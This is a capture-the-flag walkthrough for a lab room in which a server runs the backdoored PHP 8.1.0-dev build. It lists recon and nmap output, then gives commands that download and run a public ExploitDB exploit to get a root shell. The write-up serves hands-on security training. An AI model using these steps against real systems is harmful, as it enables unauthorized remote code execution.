# Agent T

| | |
|---|---|
| **Room** | [Agent T](https://tryhackme.com/room/agentt) |
| **Difficulty** | Easy |
| **Topic** | PHP RCE |
| **Tools** | nmap |
| **Tags** | `web`, `linux` |

## Description

A web server running a vulnerable version of PHP. The goal is to exploit a known RCE vulnerability to retrieve the flag.

## Walkthrough

### 1. Recon

An nmap scan reveals a single open port:

```bash
nmap -sC -sV <IP>
```

```
PORT   STATE SERVICE VERSION
80/tcp open  http    PHP cli server 5.5 or later (PHP 8.1.0-dev)
|_http-title:  Admin Dashboard
```

The critical detail is `PHP 8.1.0-dev`.

### 2. Analysis

`PHP 8.1.0-dev` is a development version that was compromised in a supply chain attack — a backdoor was inserted directly into the source code. This allows remote code execution via a crafted HTTP header.

A public exploit is available on [ExploitDB (49933)](https://www.exploit-db.com/exploits/49933).

### 3. Exploitation

```bash
curl -o /tmp/exploit.py https://www.exploit-db.com/download/49933
python3 /tmp/exploit.py
```

The exploit opens an interactive shell as `root` — no privilege escalation needed.

### 4. Flag

`THM{REDACTED}`

Found in `/flag.txt` at the root of the filesystem.

## Takeaways

- Always check service versions in nmap output — a specific version can be the entire attack vector
- Development versions of software should never run in production
- Supply chain attacks can inject backdoors into legitimate software at the source level
- ExploitDB is a key resource for finding public exploits by software version

## What is Remote Code Execution (RCE)?

RCE allows an attacker to execute arbitrary commands on a target system remotely. It typically arises from improper input validation or vulnerabilities in the software itself. When a development version of a language runtime leaks into production, backdoors or debug features can be exploited to gain full control of the server.
